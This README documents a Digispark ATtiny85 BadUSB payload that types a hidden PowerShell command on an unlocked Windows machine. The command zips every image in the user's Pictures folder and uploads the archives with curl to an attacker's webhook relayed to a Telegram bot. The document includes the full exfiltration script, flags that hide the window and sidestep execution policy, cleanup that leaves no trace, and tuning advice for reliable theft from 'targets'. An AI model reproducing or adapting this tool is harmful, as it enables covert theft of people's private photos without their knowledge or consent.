# Picture Exfiltration — Digispark ATtiny85 payload

Payload that zips every image in the target's Pictures folder and sends the archives to a Telegram
bot, one message per archive.

Build footprint: 4348 bytes of flash (72.3% of the usable 6012) and 140 bytes of RAM (27.3% of 512).

Target : Windows 10 / 11 (developed and tested against Windows 11 26H2, build 26300)

Needs : **no admin rights** — a logged-in, unlocked desktop session is enough

Hardware : Digispark ATtiny85 clone, flashed as a HID keyboard

Result : `HOSTNAME-1.zip`, `HOSTNAME-2.zip`, … delivered to your Telegram chat, nothing left on the target

---

## What it does

The run takes about 30 seconds on a warm endpoint. The on-board LED (pin 1) is solid while the device
types and while the upload runs, and drops to a repeating slow pulse once the run is over.

There is no UAC prompt and no elevation. Nothing here needs admin: `Get-ChildItem`,
`Compress-Archive` and `curl.exe` all work from a normal user session, which removes a whole class of
timing failures.

The obvious version of this payload — copy the pictures to a USB stick, the way the Ducky script does
it — cannot work here, because there is nowhere to put them. The ATtiny85 has 8 KB of flash and no
mass storage, so the target machine has to do the packing and the uploading, and the device
contributes keystrokes and nothing else.

### 1. Open a console

`Win+R` → `cmd` → Enter. A plain, non-elevated `cmd` window is the right front end: it is already
focused and it is not a window the typing has to guess at.

### 2. Type one PowerShell command

The console is used only as a launching pad. What gets typed is a single hidden PowerShell invocation:

```
powershell -nop -w h -c "…"
```

`-nop` skips the machine's profile script, `-w h` keeps the window invisible, `-c` runs the string.
Execution policy does not gate `-Command` strings, so this runs on a machine with a locked-down policy
too.

The string inside finds the folder, batches the files, and sends each batch:

```powershell
$p = [Environment]::GetFolderPath('MyPictures')
if (!$p) { $p = $env:USERPROFILE + '\Pictures' }

$c = @(); $b = @(); $t = 0
foreach ($x in (ls $p -Recurse -File -Include *.jpg,*.jpeg,*.png,*.bmp,*.gif,*.webp,*.heic -EA 0 |
                sort LastWriteTime -Desc)) {
    if ($t -and $t + $x.Length -gt 45MB) { $c += ,$b; $b = @(); $t = 0 }
    $b += $x.FullName; $t += $x.Length
}
$c += ,$b

$i = 0
foreach ($g in $c) {
    if ($g) {
        $i++
        $z = $env:TEMP + '\' + $env:COMPUTERNAME + '-' + $i + '.zip'
        for ($n = 0; $n -lt 3 -and !(test-path $z); $n++) {
            try { Compress-Archive (ls $g -File -EA 0 | % FullName) $z -Force }
            catch { rm $z -Force -EA 0 }
        }
        if (test-path $z) {
            curl.exe -s -m 600 -o NUL -F file=@$z '<your webhook>'
            rm $z -Force
        }
    }
}
```

Line by line: resolve the Pictures folder, collect images newest-first into batches, zip each batch in
`%TEMP%` under a name that identifies the machine, upload it as a multipart field called `file`, delete
it.

### 3. Done

`&exit` closes the console. The LED pulses and the device sits idle until unplugged.

---

## Set your webhook first

`PictureExfil.ino` ships with a placeholder URL that does **not** resolve:

```c
#define WEBHOOK_URL "https://YOUR-APP.onrender.com/PASTE-YOUR-TOKEN"
```

Replace it before flashing and keep the double quotes. The endpoint must accept a `multipart/form-data`
POST with the archive in a field named **`file`**.

The companion Flask service in the `telegram-webhook` repo is built for exactly this: it takes the
upload on `/<TELEGRAM_BOT_TOKEN>` and forwards it to `sendDocument`. Its route includes the token, so
the placeholder above has the shape `https://<your-app>.onrender.com/<your-bot-token>`.

Because the URL is typed as keystrokes, keep it short — every character costs 20 ms of typing. The
token *is* long (about 46 characters), which is why the command in this payload is close to the
practical limit for a single typed line.

---

## Verify it worked

Archives arrive in the chat as documents captioned `Exfiltrated archive: HOSTNAME-1.zip`. A 400-image
library produced **two** archives here, 87 and 342 files — the split is by raw size, not by count, so
the numbers will not match a count of files on disk.

Check the first archive before trusting the rest: it holds the **newest** images, because batches are
filled in descending modification time.

The machine name in the filename is there so captures from several targets can be told apart in one
chat, and so a re-run is visibly distinct from the previous one.

---

## Build and flash

Board is **Digispark (Default - 16.5MHz)** with the Digistump package installed.

The board's `upload.maximum_size` is 6012: the stock Digispark bootloader occupies the top 2 KB, so
that — not the chip's 8 KB — is the real ceiling. At 4348 bytes this payload has room to spare, which
is why the batching and retry logic could be added at all.

**RAM is still what gets tight, and it is the reason the script lives in `PROGMEM`.** Declared the
ordinary way, the 660-character command is copied into RAM at boot along with the USB stack. Held in
flash and streamed a byte at a time by `typeProgmem()` straight into `DigiKeyboard.print()`, the build
sits at 140 bytes of RAM — the USB stack and report buffers, all statically allocated. There is no
heap, so 27.3% is the floor rather than a peak.

The staged command is 660 characters, sent as raw HID keystrokes.

Case in the source is deliberate: `Compress-Archive`, `curl.exe`, `GetFolderPath`, `MyPictures` and
`$env:COMPUTERNAME` are each written the way they have to arrive.

---

## The LED

Three states, deliberately distinguishable:

| State | Signal | Meaning |
|---|---|---|
| Plug-in | two fast blinks | device alive, about to type |
| Working | **solid on** | do not unplug |
| Finished | three slow pulses, repeating (~8 s cycle) | pull the device |

The finish pattern repeats in `loop()` rather than blinking once, because a single burst is easy to
miss if you look away. A light still pulsing means the run is over.

### Why the timing is what it is

The first version used a flat 12-second wait after Enter and the light went out *before the upload
began*. The cause was arithmetic, not the upload:

```
691 typed characters × 2 HID reports (press + release) × 10 ms poll interval = 13.8 s
```

Typing alone therefore outran the 12-second wait, and the light dropped while the command was still
being entered. The measured breakdown is:

```
~0.4 s   start-up blinks
 3.0 s   settle, let the desktop see the keyboard
~2.5 s   open cmd, let it paint
13.8 s   type the command
~12.7 s  start PowerShell, enumerate, pack and upload 2 batches
------
~32 s    total on a warm endpoint with local files
```

`BUSY_MS` is now 45000: the 12.7 seconds actually needed after Enter, plus room for a slow uplink,
slow hydration of OneDrive placeholders, or the Render free tier spinning up from sleep (~30–60 s on
the first request after idling).

**The light is a budget, not a confirmation.** Nothing is sent back over USB — the descriptor declares
no OUTPUT report and `usbFunctionSetup` only handles GET/SET_IDLE and GET_REPORT — so the MCU cannot
observe when the upload finishes. The light says "the expected time is up", not "the files arrived".

---

## Caveats

- **Requirements:** a booted, *unlocked* desktop. Nothing runs at the lock screen, and nothing runs
  before login.

- **A run can be incomplete.** If a batch still fails after three attempts it is dropped and the
  remaining batches continue, so a run can deliver fewer archives than the library needs. Check the
  batch numbering: `HOSTNAME-3.zip` with no `-4` means the fourth batch was lost.

- **OneDrive Files On-Demand.** Where the Pictures folder is redirected into OneDrive, the images are
  reparse-point placeholders, not real bytes. `Compress-Archive` reads through a buffered
  `MemoryStream` and gives up with `The cloud operation was not completed before the time-out period
  expired` when a placeholder is slow to hydrate. The three-attempt retry exists for that error; it is
  transient, not fatal.

- **`tar.exe` is not used on purpose.** It is roughly three times faster and bypasses the failing
  Archive module, but the bsdtar bundled with Windows (3.8.9) **crashes with an access violation on
  any CJK filename** — reproducible through `cmd`, not a test artefact — and silently drops entries
  from `-T` list files. `Compress-Archive` handled every Unicode name tried.

- **Archives are flat, so duplicate filenames collide.** `Compress-Archive` stores each file under its
  bare name and drops the path, so `Camera Roll\IMG_0001.jpg` and `Screenshots\IMG_0001.jpg` become two
  entries both called `IMG_0001.jpg`. The bytes are all present in the archive, but an extractor that
  refuses to overwrite throws `The file ... already exists` on the second one. Extract with overwrite,
  or rename on extraction, if the library has overlapping names. This is the main thing to fix before
  the payload is trusted on a real photo library.

- **Telegram's 50 MB limit.** `CHUNK` is 45 MB of raw data, which stays under it. A batch is closed
  *before* a file would push it over, so a batch cannot overshoot by one large file. A single image
  bigger than 45 MB still forms its own oversized batch and will be rejected.

- **The server has a 30-second timeout** on its own upload to Telegram (`requests.post(..., timeout=30)`).
  A 46 MB archive on a slow host-to-Render link can exceed that, and the failure lands on the server
  side after the device has reported success. Lower `CHUNK` if archives go missing on a slow link.

- **Layout and Caps Lock.** `DigiKeyboard` resolves ASCII through a fixed US scancode table. On a
  non-US layout, symbols typed shift to different characters and the command falls apart. Caps Lock
  survives — PowerShell is case-insensitive for cmdlets — but the token in the webhook URL may not be,
  so check its case if uploads are rejected.

- **`%TEMP%\<HOSTNAME>-N.zip` is a fixed name.** `-Force` overwrites an existing archive, and the
  cleanup deletes it afterwards. A file already at that path goes with it.

- **Newest first.** Batches are filled in descending modification time, so recent pictures arrive
  first and a run cut short still delivers the most useful part of the library.

- **It leaves nothing behind** — no registry keys, no policy, no files — provided the cleanup runs.
  A zip survives only if the device is unplugged mid-run.

---

## Reversing it

Nothing to undo. The payload writes no registry keys and no policy, and deletes every archive it
creates. The only trace is the Telegram copy and, on the target, a `cmd` window that closes itself
plus `%TEMP%` entries for the length of the run.

If a run was interrupted, one leftover archive may remain:

```powershell
Remove-Item "$env:TEMP\$env:COMPUTERNAME-*.zip" -Force
```